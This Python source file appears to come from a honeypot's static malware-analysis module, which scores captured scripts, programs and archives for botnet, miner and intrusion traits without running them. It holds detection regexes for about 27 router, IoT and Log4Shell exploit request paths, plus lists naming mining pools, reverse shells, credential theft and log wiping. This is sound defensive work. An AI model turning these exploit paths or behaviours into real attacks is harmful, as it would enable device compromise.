    view["truncated"] = d["changed"] and len(d["text"]) > DEOB_TEXT_KEPT
    view["_full"] = d["text"]
    return view


def _archive_summary(data: bytes, children: list | None) -> tuple[dict, list]:
    """Unpack an archive in memory and analyse every file in it. Returns (summary, [(path, bytes, analysis)])."""
    u = archivelook.unpack(data)
    analysed = []
    by_sha = {}
    for path, blob in u["files"]:
        if not blob:
            continue
        a = by_sha.get(hashlib.sha256(blob).hexdigest())
        if a is None:
            a = analyze_sample(blob, nested=True)
            by_sha[a["sha256"]] = a
        analysed.append((path, blob, a))
    rows = []
    for m in u["members"]:
        a = by_sha.get(m["sha256"]) if m["size"] else None
        rows.append({**m, "kind": a["kind"] if a else ("archive" if m["container"] else ""),
                     "type": a["type"] if a else (m["container"] + " archive" if m["container"] else ""),
                     "score": a["score"] if a else 0, "families": a["families"] if a else [],
                     "tags": a["tags"] if a else [], "arch": a.get("arch", "") if a else ""})
    if children is not None:
        children.extend(analysed[:MAX_CHILD_FILES])
    summary = {"format": u["format"], "total": u["total"], "ratio": u["ratio"], "bomb": u["bomb"],
               "notes": u["notes"], "members": rows, "file_count": len(u["files"])}
    return summary, analysed


# Rewrites LanPulse makes so a script reads top to bottom. Every script with variables or loops gets them, so on their
# own they are not hiding anything; whatever they reveal is still scored through the rewritten commands.
READABILITY_REWRITES = frozenset({"variables joined", "loop written out for each value"})

# What a maintained installer looks like, beside what it does. Installing services, downloading from named sites,
# making files executable and tidying up are exactly what installers are for, so in a script that shows several of
# these traits and none of the behaviours below, those routine actions together count for little.
_INSTALLER_TRAITS = (
    ("installs packages with a package manager",
     re.compile(r"\b(?:apt-get|apt|yum|dnf|zypper|apk|pacman|brew|pip3?|npm)\s+(?:-\S+\s+)*(?:install|add|-S)\b")),
    ("checks checksums or signatures",
     re.compile(r"\bsha(?:256|512|1)?sum\b|\bshasum\b|\bgpg\s+(?:--\S+\s+)*--(?:verify|dearmor|import)|signed-by=|\bcosign\s+verify|\bminisign\b")),
    ("has usage or help text", re.compile(r"\busage\s*\(\)|\bUsage:|--help\b", re.I)),
    ("stops on errors (set -e)", re.compile(r"^[ \t]*set[ \t]+-[a-z]*e|^[ \t]*set[ \t]+-o[ \t]+errexit", re.M)),
    ("is organised into functions", None),
    ("is long and structured (150+ commands)", None),
    # Small installers (a page of commands, no functions or help) show these instead.
    ("downloads a tagged release from its project's GitHub page",
     re.compile(r"https://github\.com/[\w.-]+/[\w.-]+/releases/(?:download|latest)/")),
    ("creates a no-login account for its service",
     re.compile(r"\b(?:useradd|adduser)\b(?=[^\n;&|]{0,200}?\s(?:--system\b|-[a-zA-Z]{0,8}r))[^\n;&|]{0,200}?/s?bin/(?:false|nologin)\b")),
    ("installs its program with the install command", re.compile(r"^[ \t]*(?:sudo[ \t]+)?install[ \t]+-", re.M)),
)
# A real installer names what it installs. One that installs a miner is not given the benefit of the doubt: miners are
# often fetched from their project's own release page and set up as a service exactly like any other program.
_INSTALLS_MINER = re.compile(r"\b(?:xmrig|minerd|cpuminer|nbminer|t-rex|lolminer|ccminer|ethminer|srbminer)\b", re.I)
ROUTINE_INSTALL_TAGS = frozenset({"download", "pipe-to-shell", "make-executable", "run-dropped-file", "deletes-files",
                                  "persistence-cron", "persistence-startup", "persistence-systemd", "account-change",
                                  "kill-processes", "process-discovery", "account-discovery", "recon", "recon-network"})
ROUTINE_INSTALL_CAP = 20


def installer_traits(text: str, command_lines: int) -> list[str]:
    """Which installer traits a script shows (see _INSTALLER_TRAITS)."""
    found = [label for label, rx in _INSTALLER_TRAITS if rx is not None and rx.search(text)]
    if len(re.findall(r"^[ \t]*(?:function[ \t]+)?[A-Za-z_][\w-]*[ \t]*\(\)[ \t]*\{?[ \t]*$", text, re.M)) >= 5:
        found.append(_INSTALLER_TRAITS[4][0])
    if command_lines >= 150:
        found.append(_INSTALLER_TRAITS[5][0])
    return found


# Any one of these means the script is not treated as an ordinary installer, however tidy it looks.
INSTALLER_BLOCK_TAGS = frozenset({"reverse-shell", "miner", "miner-cleanup", "ssh-key-plant", "ssh-password-attack",
                                  "ssh-scan", "cover-tracks", "disable-defenses", "credential-dump-shadow",
                                  "ssh-private-key-access", "credential-access", "container-escape", "iot-botnet-probe"})
INSTALLER_BLOCK_BEHAVIORS = frozenset({"irc-c2", "ssh-worm", "ssh-passwords", "irc-command-exec", "competitor-cleanup",
                                       "miner-execution", "credential-access", "firewall-tampering", "boot-persistence",
                                       "account-tampering", "ssh-key-artifact"})
_HIDDEN_DROP = re.compile(r"(?:/tmp|/dev/shm|/var/tmp|/run/user/\d+)/\.[\w.-]|(?:^|[\s;&|])\./\.[\w-]", re.M)


_LAN_NETS = tuple(ipaddress.ip_network(n) for n in ("10.0.0.0/8", "172.16.0.0/12", "192.168.0.0/16", "127.0.0.0/8",
                                                     "169.254.0.0/16", "100.64.0.0/10", "::1/128", "fc00::/7", "fe80::/10"))


def _off_lan_ip(s: str) -> bool:
    """True for an IP address outside the LAN and loopback ranges. Installers name names; a download from a bare
    address on the internet (documentation ranges included, since samples use them) is how droppers fetch payloads."""
    try:
        a = ipaddress.ip_address(s)
    except ValueError:
        return False
    return not any(a in n for n in _LAN_NETS if n.version == a.version)


def _installer_context(text: str, cmd_lines: list[str], tags: list[str], script_analysis: dict, deob) -> list[str]:
    """The installer traits of a script that has at least three of them and none of the blocking signs, else []."""
    if not text or set(tags) & INSTALLER_BLOCK_TAGS or _INSTALLS_MINER.search(text):
        return []
    if {b["id"] for b in (script_analysis or {}).get("behaviors", [])} & INSTALLER_BLOCK_BEHAVIORS:
        return []
    traits = installer_traits(text, len(cmd_lines))
    if len(traits) < 3:
        return []
    urls = [u["value"] for u in (script_analysis or {}).get("iocs", {}).get("urls", [])]
    if any(_off_lan_ip(re.sub(r"^\w+(?:\+\w+)?://(?:[^@/]*@)?\[?([^/:\]]+).*", r"\1", u)) for u in urls):
        return []
    if _HIDDEN_DROP.search(text) or any(_off_lan_ip(ip) for ln in cmd_lines if "download" in classify_command(ln)
                                        for ip in RE_IP.findall(ln)):
        return []
    if any(h["data"][:4] == b"\x7fELF" or h["data"][:2] == b"MZ"
           for h in staticlook.decode_blobs(text[:400_000])):         # a program hidden inside the script
        return []
    return traits


_QUOTED = re.compile(r'"(?:[^"\\\n]|\\.){0,2000}"|\'(?:[^\'\\\n]|\\.){0,2000}\'')
_YARA_RULE = re.compile(r"^[ \t]*(?:(?:private|global)[ \t]+)*rule[ \t]+\w+(?:[ \t]*:[ \t]*[\w \t]+)?\s*\{", re.M)
_SNORT_RULE = re.compile(r"^[ \t]*(?:alert|drop|reject|pass)[ \t]+(?:tcp|udp|ip|icmp|http|dns|tls)[ \t][^\n]*\([ \t]*msg[ \t]*:", re.M)


def _is_detection_rules(text: str) -> bool:
    """A file of YARA, Sigma or Snort/Suricata rules (and nothing that runs: no #! line)."""
    if text.startswith("#!"):
        return False
    head = text[:200_000]
    return bool(_YARA_RULE.search(head) and re.search(r"\bcondition[ \t]*:", head)
                or re.search(r"^logsource\s*:", head, re.M) and re.search(r"^detection\s*:", head, re.M)
                or _SNORT_RULE.search(head))


_ACCESS_LOG_LINE = re.compile(r'^\S+ \S+ \S+ \[[^\]\n]{10,40}\] "[A-Z]{3,9} [^"\n]*" \d{3} ')


def _is_access_log(text: str) -> bool:
    """A web server access log (common/combined format): the requests in it were sent to this server, not by it."""
    lines = [ln for ln in text[:200_000].splitlines() if ln.strip()][:400]
    return bool(lines) and sum(1 for ln in lines if _ACCESS_LOG_LINE.match(ln)) >= max(1, len(lines) * 0.8)


_PROSE_WORDS = re.compile(r"\b(?:the|a|an|is|are|was|it|its|to|of|and|that|this|with|for|by|from|on|in|or|you|your|should|then)\b", re.I)
_COMMAND_START = re.compile(r"\s*(?:[$#>]\s*)?(?:sudo\s+)?(?:[A-Za-z_]\w*=|[./~]|[({\[]|(?:wget|curl|tftp|ftpget|cd|chmod|chattr|rm|cp|mv|"
                            r"echo|printf|cat|sh|bash|nohup|busybox|export|crontab|kill|pkill|killall|useradd|usermod|chpasswd|"
                            r"systemctl|service|iptables|perl|python\d?|php|nc|ncat|socat|mkdir|tar|eval|exec|source|set|unset|"
                            r"history|if|for|while|case|function|do|done|then|fi|esac|import|def|class|use|my)\b)")


def _is_prose(text: str) -> bool:
    """An article, advisory or note: every line is a written sentence, so the commands and malware names in it are
    quoted, not run. Any line that starts like a command, a #! line, or a download from a bare internet address keeps
    the file treated as a script, because a shell would still run what follows a `;` in a sentence."""
    if text.startswith("#!") or len(text) > 200_000:
        return False
    lines = [ln.strip() for ln in text.splitlines() if ln.strip()]
    if not lines or any(_COMMAND_START.match(ln) for ln in lines):
        return False
    sentences = sum(1 for ln in lines if len(ln.split()) >= 6 and len(_PROSE_WORDS.findall(ln)) >= 2)
    if sentences < max(1, len(lines) * 0.6):
        return False
    if any(_off_lan_ip(ip) for ln in lines if "download" in classify_command(ln[:MAX_CMD_LEN]) for ip in RE_IP.findall(ln)):
        return False
    return not re.search(r"\|\s*(?:sudo\s+)?(?:ba|da|z)?sh\b|\bbase64\s+(?:-d|--decode)\b|/dev/tcp/|<\?php|\$\(|`[^`\n]*\|", text)


# Login records and system logs: an intruder clears these together with the shell history.
_LOG_TARGET = re.compile(r"/var/log/(wtmp|btmp|lastlog|auth\.log|secure|messages|syslog|audit|utmp)\b")
_IMAGE_PREP = re.compile(r"\bcloud-init\s+clean\b|/etc/machine-id\b|/etc/ssh/ssh_host_|\bvirt-sysprep\b")


def _wipes_logs(lines: list[str]) -> list[str]:
    """Names of the system logs a script clears, when it clears at least two and the shell history as well. Preparing a
    machine image clears the same files, but also the machine's identity (machine-id, SSH host keys)."""
    tagged = "\n".join(ln for ln in lines if "cover-tracks" in classify_command(ln[:MAX_CMD_LEN]))
    logs = sorted(set(_LOG_TARGET.findall(tagged)))
    history = re.search(r"history\s+-c|HISTFILE|HISTSIZE|\.bash_history", tagged)
    return logs if len(logs) >= 2 and history and not _IMAGE_PREP.search("\n".join(lines)) else []


def _decoded_text(text: str) -> str:
    """Readable text decoded from base64 or \\x escapes in a script (programs and archives are handled elsewhere)."""
    out = []
    for hidden in staticlook.decode_blobs(text):
        d = hidden["data"]
        if len(d) < 16 or d[:4] == b"\x7fELF" or d[:2] == b"MZ" or archivelook.kind(d):
            continue
        head = d[:4096]
        if sum(1 for c in head if c in (9, 10, 13) or 32 <= c < 127) / len(head) >= 0.95:
            out.append(d[:200_000].decode("latin-1", "replace"))
    return "\n".join(out)


_HEREDOC = re.compile(r"<<-?\s*(['\"]?)([A-Za-z_][\w]*)\1")


def _command_lines(text: str) -> list[str]:
    """Lines of a script worth matching against CMD_RULES: no blanks or comments, and no help or banner text that
    `cat <<EOF` prints to the terminal. A here-document written to a file or piped on (cat > /etc/cron.d/x <<EOF,
    cat <<EOF | sh) is kept, since what it writes is what the script does."""
    out, end_word = [], None
    for ln in text.splitlines():
        s = ln.strip()
        if end_word is not None:
            if s == end_word:
                end_word = None
            continue
        if not s or s.startswith("#"):
            continue
        m = _HEREDOC.search(s)
        if m and re.match(r"(?:\w+=\S*\s+)*cat\b", s) and not re.search(r"[>|]", s[:m.start()] + s[m.end():]):
            end_word = m.group(2)
        out.append(ln)
        if len(out) >= MAX_CMDS:
            break
    return out


# Public mining pools: a script that points a miner at one of these is setting up mining, not just killing a rival.
_MINER_POOL = re.compile(r"\b(?:c3pool\.(?:org|com)|supportxmr\.com|moneroocean\.stream|nanopool\.org|"
                         r"hashvault\.pro|herominers\.com|minexmr\.com|2miners\.com|unmineable\.com|f2pool\.com|xmrpool\.eu)\b", re.I)

# Exploits for routers, cameras and DVRs that IoT bots carry to spread: (name, pattern). Each request is specific to
# one device's flaw, so finding it means the file attacks that device. A program that carries one is a spreader.
IOT_EXPLOITS = [
    ("Huawei HG532 router, CVE-2017-17215", r"/ctrlt/DeviceUpgrade_1"),
    ("Realtek SDK miniigd UPnP, CVE-2014-8361", r"/picsdesc\.xml[\s\S]{0,400}?AddPortMapping|NewInternalClient>`"),
    ("Dasan GPON router, CVE-2018-10561/10562", r"/GponForm/diag_Form"),
    ("D-Link HNAP, CVE-2015-2051", r"/HNAP1/?[\s\S]{0,300}?SOAPAction[^\n]{0,80}(?:GetDeviceSettings|`|\$\()"),
    ("Netgear setup.cgi command injection", r"setup\.cgi\?next_file=netgear\.cfg&todo=syscmd"),
    ("ThinkPHP 5 remote code execution", r"invokefunction&function=call_user_func_array"),
    ("JAWS web server DVR shell", r"/shell\?cd\+/tmp"),
    ("Linksys E-series tmUnblock.cgi", r"tmUnblock\.cgi"),
    ("ZyXEL ViewLog.asp, CVE-2017-18368", r"/cgi-bin/ViewLog\.asp[\s\S]{0,300}?remote_host"),
    ("MVPower DVR shell", r"/shell\?(?:cd|wget|busybox)"),
    ("Eir D1000 TR-064, CVE-2016-10372", r"urn:dslforum-org:service:Time:1[\s\S]{0,300}?NewNTPServer1>`"),
    ("Zyxel/Vacron/LILIN command injection", r"board\.cgi\?cmd=|/cgi-bin/supervisor/CloudSetup\.cgi"),
    ("Hikvision camera, CVE-2021-36260", r"/SDK/webLanguage"),
    ("TP-Link Archer AX21, CVE-2023-1389", r"/cgi-bin/luci/;stok=/locale\?form=country"),
    ("Zyxel firewall, CVE-2022-30525", r"/ztp/cgi-bin/handler"),
    ("DrayTek Vigor, CVE-2020-8515", r"/cgi-bin/mainfunction\.cgi[\s\S]{0,300}?(?:keyPath|cvmcfgupload|rtick)"),
    ("Tenda router, CVE-2020-10987", r"/goform/setUsbUnload"),
    ("Ruckus Wireless, CVE-2023-25717", r"/forms/doLogin\?[^\n]{0,200}?\$\("),
    ("Four-Faith router, CVE-2024-12856", r"/apply\.cgi[\s\S]{0,400}?adj_time_(?:year|hour)"),
    ("D-Link NAS, CVE-2024-3273", r"/cgi-bin/nas_sharing\.cgi\?[^\n]{0,200}?system="),
    ("LB-Link router, CVE-2023-26801", r"/goform/set_LimitClient_cfg"),
    ("Realtek SDK UDP 9034, CVE-2021-35394", r"\borf;\s*(?:cd|wget|curl|tftp|busybox|echo|sh)\b"),
    ("Realtek-based ONT formPing", r"/boaform/admin/formPing"),
    ("D-Link UPnP gena.cgi, CVE-2019-17621", r"/gena\.cgi\?service=[^\n]{0,40}?(?:`|\$\()"),
    ("Apache path traversal, CVE-2021-41773/42013", r"/cgi-bin/(?:\.%2e|%%32%65|\.%%32%65)/"),
    ("PHPUnit eval-stdin, CVE-2017-9841", r"POST\s+\S*phpunit/src/Util/PHP/eval-stdin\.php|eval-stdin\.php[\s\S]{0,200}?<\?php"),
    ("Log4j (Log4Shell), CVE-2021-44228", r"\$\{jndi:(?:ldaps?|rmi|dns|iiop|https?)://"),
]
_IOT_EXPLOITS = [(n, re.compile(p, re.I)) for n, p in IOT_EXPLOITS]
IOT_ARCHES = ("MIPS", "ARM", "SuperH", "PowerPC", "m68k", "SPARC")


def iot_exploits(text: str) -> list[str]:
    """Names of the known router and IoT exploits whose requests appear in the text."""
    return [n for n, rx in _IOT_EXPLOITS if rx.search(text)]


# The lowest score of a file named as a known family: the top of the dashboard's "high" band starts at 60.
FAMILY_SCORE_FLOOR = 60
# Labels that describe what a script does to other malware rather than name a family of its own.
FLOORLESS_FAMILIES = frozenset({"Miner-related cleanup / competitor removal"})


REPUTATION_SCORE = 75
REPUTATION_LABEL = "Known malware (MalwareBazaar)"


def apply_reputation(a: dict) -> dict:
    """Lift a stored analysis to REPUTATION_SCORE when MalwareBazaar has this exact file under a malware name. An exact
    SHA-256 match is someone else's confirmed sample, stronger than anything read from the strings. Idempotent."""
    mb = a.get("malwarebazaar") if isinstance(a.get("malwarebazaar"), dict) else {}
    sig = str(mb.get("signature") or "").strip()
    ev = [e for e in a.get("score_evidence") or [] if e.get("label") != REPUTATION_LABEL]
    base = sum(int(e.get("points") or 0) for e in ev) if len(ev) != len(a.get("score_evidence") or []) else int(a.get("score") or 0)
    if mb.get("status") == "found" and sig and base < REPUTATION_SCORE:
        ev.append({"label": REPUTATION_LABEL, "points": REPUTATION_SCORE - base, "confidence": "confirmed",
                   "source": "MalwareBazaar", "explanation": f"MalwareBazaar has this exact file (same SHA-256) as {sig[:60]}."})
        a["score"] = REPUTATION_SCORE
    else:
        a["score"] = min(100, base)
    a["score_evidence"] = ev
    return a


def _rules_version() -> str:
    """A fingerprint of the static analysis code. Stored with each analysis, so files captured before a rule changed
    are re-analysed in the background (HoneypotAnalysis.reanalyze_stale) instead of keeping an old family and score."""
    h = hashlib.sha1()
    for mod in ("honeyanalysis", "scriptlook", "staticlook", "archivelook"):
        try:
            h.update(pathlib.Path(__file__).with_name(mod + ".py").read_bytes())
        except OSError:
            h.update(mod.encode())
    return h.hexdigest()[:12]


RULES_VERSION = _rules_version()


def analyze_sample(data: bytes, nested: bool = False, children: list | None = None) -> dict:
    """Static look at one captured file. Never runs it. An archive is unpacked in memory and each file in it analysed
    (not when nested, which is how its members are analysed); a shell script is also deobfuscated. When children is
    a list, files found inside (archive members, programs decoded from a script) are appended to it as
    (path, bytes, analysis) so the caller can keep them as samples of their own."""
    h = hashes(data)
    ident = identify(data)
    ent = entropy(data)
    strs = printable_strings(data)
    blob = "\n".join(strs)
    notes, families = [], []
    if ent >= 7.2 and ident["kind"] in ("elf", "pe", "data"):
        notes.append(f"High entropy ({ent}): the file is probably packed or encrypted, so most of its strings are hidden.")
    if b"UPX!" in data[:4096] or b"UPX!" in data[-4096:]:
        notes.append("Packed with UPX (a common packer for small malware).")
    upx_tampered = ident["kind"] in ("elf", "pe") and staticlook.upx_tampered(data)
    if upx_tampered:
        notes.append("Packed with UPX, but the UPX! marks in its header were overwritten so `upx -d` refuses to unpack it. "
                     "Ordinary software has no reason to do this; IoT bots do it to slow analysis.")
    if ident["kind"] == "elf" and ident.get("static"):
        notes.append("Statically linked: many library dependencies are bundled into the executable. This can improve portability across compatible Linux systems; static linking alone does not establish maliciousness or identify the target device.")
    if ident["kind"] == "elf" and len(data) < 200_000 and ident.get("arch") in ("MIPS", "ARM", "SuperH", "PowerPC", "m68k", "SPARC"):
        notes.append(f"Built for {ident['arch']}: aimed at routers and IoT devices rather than PCs.")
    # Text/script evidence is inspected in full: printable_strings intentionally drops short
    # tokens such as IRC commands and TFTP, which are meaningful only in their surrounding context.
    family_text = (re.sub(r"\\(?:r\\n|n|r|t)", " ", data[:200_000].decode("latin-1", "replace"))
                   if ident["kind"] in ("script", "text", "web") else
                   program_text(data) if ident["kind"] in ("elf", "pe", "data") else blob)
    rules_file = ident["kind"] in ("script", "text") and _is_detection_rules(family_text)
    if rules_file:
        # YARA, Sigma and Snort rules quote what they look for: a Mirai rule contains "/bin/busybox ECCHI". The quoted
        # patterns are not the file's own behaviour, so only the text around them is read.
        family_text = _QUOTED.sub('""', family_text)
        notes.append("Detection rules (YARA, Sigma or Snort): the malware names and commands quoted in them are what "
                     "they look for, so they are not counted as this file's behaviour.")
    xor_tables, hidden_strings, b64_text, stack = [], "", "", {"strings": []}
    if ident["kind"] in ("elf", "pe", "data"):
        xor_tables = staticlook.hidden_tables(data)
        stack = staticlook.stack_strings(data)
        if stack["raw"]:
            have = {(t["method"], t["key"]) for t in xor_tables}
            for t in staticlook.hidden_tables(stack["raw"]):
                if (t["method"], t["key"]) not in have:
                    xor_tables.append({**t, "how": t["how"] + ", built on the stack"})
        hidden_strings = "\n".join(x for t in xor_tables for x in t["strings"])
        for t in xor_tables:
            notes.append(f"Hides {len(t['strings'])} strings with {t['how']}, the way Mirai, its forks and other Linux bots "
                         f"hide their C2 name, passwords and paths. Decoded: " + ", ".join(t["strings"][:12])
                         + ("…" if len(t["strings"]) > 12 else ""))
        plain_text = family_text                     # without the strings only its code puts together
        if stack["strings"]:
            family_text += "\n" + "\n".join(stack["strings"])
        # base64 text inside a program (Go and Python-built bots keep commands and URLs this way)
        b64_text = _decoded_text(blob[:400_000])
        if b64_text:
            hidden_strings = (hidden_strings + "\n" + b64_text).strip("\n")
            notes.append("Carries base64-encoded text, decoded: " + b64_text[:200].replace("\n", " ")
                         + ("…" if len(b64_text) > 200 else ""))
    access_log = ident["kind"] in ("script", "text") and _is_access_log(family_text)
    if access_log:
        notes.append("Web server access log: the exploit requests and commands in it were sent to this server by others, "
                     "so they are not counted as this file's behaviour.")
        exploits = []
    elif ident["kind"] in ("script", "text", "web"):
        # In text, only a line that sends the request counts; a note or an IDS rule that names the path does not.
        exploits = iot_exploits("\n".join(ln for ln in family_text.splitlines()
                                          if re.search(r"\b(?:curl|wget|nc|ncat|printf|echo|POST|GET)\b|socket", ln)))
    else:
        exploits = iot_exploits(family_text + "\n" + hidden_strings)
    prose = ident["kind"] in ("script", "text") and not rules_file and not access_log and _is_prose(family_text)
    if prose:
        notes.append("Reads like an article or note, not a script: every line is a sentence. The malware names and "
                     "commands quoted in it are not counted as this file's behaviour.")
        exploits = []
    families.extend([] if prose else family_hints(family_text, executable_iot_elf=bool(
        ident["kind"] == "elf" and ident.get("loadable") and ident.get("arch") in ("MIPS", "ARM", "SuperH", "PowerPC", "m68k", "SPARC")
    )))
    markers = family_markers(family_text, families) if families else []
    if hidden_strings:
        # Mirai forks often list rival bots' commands (KILLATTK) to kill them, so a Gafgyt word in the hidden table is
        # a kill target, not a second family.
        families.extend(f for f in family_hints(hidden_strings) if f not in families and f != "Gafgyt / Bashlite-style botnet")
    if any(t.get("family") == "XorDDoS" for t in xor_tables) and "XorDDoS-style Linux DDoS bot" not in families:
        families.append("XorDDoS-style Linux DDoS bot")     # its published key decoded the strings
    if any(t.get("family") == "Kitty" for t in xor_tables) and "AISURU / AIRASHI botnet" not in families:
        families.append("AISURU / AIRASHI botnet")          # Kitty is the earlier name of the same line of bots
    bots = {"Mirai-style IoT botnet", "Gafgyt / Bashlite-style botnet", "IRC-controlled Linux botnet", "XorDDoS-style Linux DDoS bot",
            "Mozi P2P IoT botnet", "Hajime P2P IoT worm", "BillGates / Elknot DDoS bot"}
    if {"Mozi P2P IoT botnet", "Hajime P2P IoT worm"} & set(families) and "Mirai-style IoT botnet" in families \
            and not _FAMILY[0][1].search(family_text):
        # Mozi and Hajime carry the same busybox and watchdog strings as Mirai; their own markers say which it is.
        families.remove("Mirai-style IoT botnet")
    mirai_table = any(t.get("method") in ("xor", "add", "rot") for t in xor_tables)
    if (mirai_table and not {"XorDDoS-style Linux DDoS bot", "Mozi P2P IoT botnet", "Hajime P2P IoT worm"} & set(families)
            or exploits and ident["kind"] == "elf" and ident.get("arch") in IOT_ARCHES and not bots & set(families)) \
            and "Mirai-style IoT botnet" not in families:
        # An XOR string table is how Mirai hides its configuration; router exploits in a router-CPU program are how
        # Mirai-style bots spread. Either is family-specific behaviour, not a word in the strings.
        families.insert(0, "Mirai-style IoT botnet")
    script_tags, script_analysis, deob, archive, archive_files = {}, {}, None, None, []
    tagged_lines: list[dict] = []
    readable, cmd_lines = "", []
    if ident["kind"] in ("script", "text", "web"):
        text = data[:200_000].decode("latin-1", "replace")
        deob = deobfuscation_view(data[:scriptlook.MAX_INPUT].decode("latin-1", "replace"))
        plain = deob.pop("_full")
        readable = plain if deob["changed"] else text
        if rules_file:
            readable = _QUOTED.sub('""', readable)
        cmd_lines = [] if access_log or prose else _command_lines(readable)
        # Text hidden as base64 or \x escapes inside the file (a Python or Perl stager that exec()s a decoded reverse
        # shell, a PHP file that eval()s one). The shell rewrite above already reads `echo ... | base64 -d | sh`; this
        # covers every language, so what the hidden text does counts the same as if it were written out.
        hidden_text = "" if access_log else _decoded_text(data[:400_000].decode("latin-1", "replace"))
        if hidden_text:
            cmd_lines = cmd_lines + _command_lines(hidden_text)[:MAX_CMDS]
            for fam in family_hints(hidden_text):
                if fam not in families:
                    families.append(fam)
        ca = analyze_commands(cmd_lines)
        script_tags = {"tags": ca["tags"], "score": ca["score"]}
        # Which line of the file shows each command pattern, so an AI report can cite the line (line:N) that backs a
        # claim such as "persists with a crontab entry". Lines of the file as captured; rewritten-only lines are left out.
        tagged_lines = []
        commands = set(cmd_lines)
        for n, ln in enumerate(text.splitlines()[:20_000], 1):
            if len(tagged_lines) >= 80:
                break
            if ln in commands:
                t = [x for x in classify_command(ln[:MAX_CMD_LEN]) if x in TAG_INFO]
                if t:
                    tagged_lines.append({"line": n, "text": ln.strip()[:240], "tags": t})
        script_analysis = analyze_script(data)
        if deob["changed"]:
            # What the rewritten script does, beside what the original lines show. Line numbers of findings that only
            # appear after rewriting refer to the rewritten text.
            after = analyze_script(plain[:200_000].encode("latin-1", "replace"))
            known = {b["id"] for b in script_analysis["behaviors"]}
            for b in after["behaviors"]:
                if b["id"] not in known:
                    script_analysis["behaviors"].append({**b, "deobfuscated": True})
            script_analysis["behavior_score"] = min(100, script_analysis["behavior_score"] + sum(
                {"high": 25, "medium": 15, "low": 5}.get(b["confidence"], 0) for b in after["behaviors"] if b["id"] not in known))
            _merge_iocs(script_analysis["iocs"], after["iocs"])
        script_analysis["iocs"]["payload_names"] = [f"{b['name']} ({b['arch']})" for b in deob["arch_binaries"]][:40]
        if not deob["changed"] and not deob["downloads"] and not deob["arch_binaries"]:
            deob = None
        if children is not None:                            # programs and archives hidden in the script as base64 or \x
            for hidden in staticlook.decode_blobs(data[:400_000].decode("latin-1", "replace")):
                if hidden["data"][:4] == b"\x7fELF" or hidden["data"][:2] == b"MZ" or archivelook.kind(hidden["data"]):
                    children.append((f"decoded from line {hidden['line']} ({hidden['how']})", hidden["data"],
                                     analyze_sample(hidden["data"], nested=not archivelook.kind(hidden["data"]))))
    elif ident["kind"] == "archive" and not nested:
        archive, archive_files = _archive_summary(data, children)
    elif b64_text:
        # shell commands a program keeps base64-encoded count as the program's own commands
        ca = analyze_commands(_command_lines(b64_text)[:MAX_CMDS])
        if ca["tags"]:
            script_tags = {"tags": ca["tags"], "score": ca["score"]}
    tags = list(script_tags.get("tags", []))
    if exploits and "iot-exploit" not in tags:
        tags.append("iot-exploit")
    if "Cryptocurrency miner" in families and script_analysis:
        # A script that only names a miner to kill it is not a miner, but a miner's own pool configuration is.
        miner_config = (re.search(r'"pools"\s*:\s*\[', blob) is not None or RE_XMR.search(family_text) is not None
                        or _MINER_POOL.search(_without_kill_lines(family_text)) is not None)
        if not miner_config and not any(x["id"] == "miner-execution" for x in script_analysis.get("behaviors", [])):
            families.remove("Cryptocurrency miner")
        if any(x["id"] == "competitor-cleanup" for x in script_analysis.get("behaviors", [])):
            families.append("Miner-related cleanup / competitor removal")
    if families and not any(t == "miner" for t in tags) and "Cryptocurrency miner" in families:
        tags.append("miner")
    if ident["kind"] in ("elf", "pe", "data") and stack["strings"]:
        told = family_markers("\n".join(stack["strings"]), families) or (stack["strings"] if families else [])
        if told:
            notes.append("Builds some of its strings one piece at a time in its code so they don't show as text. "
                         "Read from the instructions: " + ", ".join(told[:12]))
    score = script_tags.get("score", 0)
    evidence = [{"label": TAG_INFO[t]["label"], "points": TAG_INFO[t]["weight"], "confidence": "heuristic",
                 "source": "command patterns", "explanation": f"Matches the {TAG_INFO[t]['attack']} pattern."}
                for t in script_tags.get("tags", []) if t in TAG_INFO]
    wiped = _wipes_logs(cmd_lines)
    if wiped:
        pts = min(25, 100 - min(score, 100))
        evidence.append({"label": "Wipes login records", "points": pts, "confidence": "heuristic", "source": "command patterns",
                         "explanation": "Clears " + ", ".join(wiped) + " and the shell history, which together hide who "
                                        "logged in and what they did (T1070.002)."})
        score += pts
    if exploits:
        pts = TAG_INFO["iot-exploit"]["weight"] if "iot-exploit" not in script_tags.get("tags", []) else 0
        evidence.append({"label": "Router / IoT exploits", "points": pts, "confidence": "heuristic", "source": "text inside the file",
                         "explanation": "Carries the request that exploits: " + "; ".join(exploits[:5])
                                        + ". Bots send these to other devices to spread (T1190)."})
        score = min(100, score + pts)
    if xor_tables:
        evidence.append({"label": "Hidden string table", "points": 15, "confidence": "heuristic", "source": "byte patterns",
                         "explanation": "Strings such as " + ", ".join(xor_tables[0]["words"][:6]) + " are stored with "
                                        + xor_tables[0]["how"] + " so they don't show as plain text, as Mirai and other bots do (T1027)."})
        score = min(100, score + 15)
    if ident["kind"] in ("elf", "pe"):
        if score < 40:
            evidence.append({"label": "Executable program", "points": 40 - score, "confidence": "heuristic", "source": "file type",
                             "explanation": "Captured executables start at a minimum triage score; this says nothing about what the program does."})
        score = max(score, 40)
        if upx_tampered:        # above the floor: an altered packer header is something the program did, not its type
            pts = min(15, 100 - score)
            evidence.append({"label": "Altered UPX header", "points": pts, "confidence": "heuristic", "source": "byte patterns",
                             "explanation": "Packed with UPX and the UPX! marks overwritten so standard tools can't unpack it (T1027.002)."})
            score += pts
    if families:
        evidence.append({"label": "Family hint: " + ", ".join(families[:3]), "points": min(25, 100 - min(score, 100)),
                         "confidence": "heuristic", "source": "text inside the file",
                         "explanation": "Text in the file resembles a known family. A hint, not a verdict."
                                        + (" Found: " + "; ".join(m[:80] for m in markers[:4]) if markers else "")})
        score = min(100, score + 25)
    hiding = [t for t in (deob or {}).get("techniques", []) if t["how"] not in READABILITY_REWRITES]
    if hiding:
        evidence.append({"label": "Obfuscated script", "points": min(10, 100 - min(score, 100)), "confidence": "heuristic",
                         "source": "script deobfuscation",
                         "explanation": "Hides its commands with " + ", ".join(t["how"] for t in hiding[:4])
                                        + ". LanPulse rewrote it by reading alone (T1027)."})
        score = min(100, score + 10)
    if deob and len({b["arch"] for b in deob["arch_binaries"]}) >= 3:
        arches = sorted({b["arch"] for b in deob["arch_binaries"]})
        notes.append(f"Fetches or names builds for {len(arches)} processor types ({', '.join(arches[:8])}), "
                     "the way IoT botnet loaders pick the build that runs on the device.")
        evidence.append({"label": "Multi-architecture loader", "points": min(15, 100 - min(score, 100)),
                         "confidence": "heuristic", "source": "script deobfuscation",
                         "explanation": "Names programs built for several processors, typical of IoT botnet droppers."})
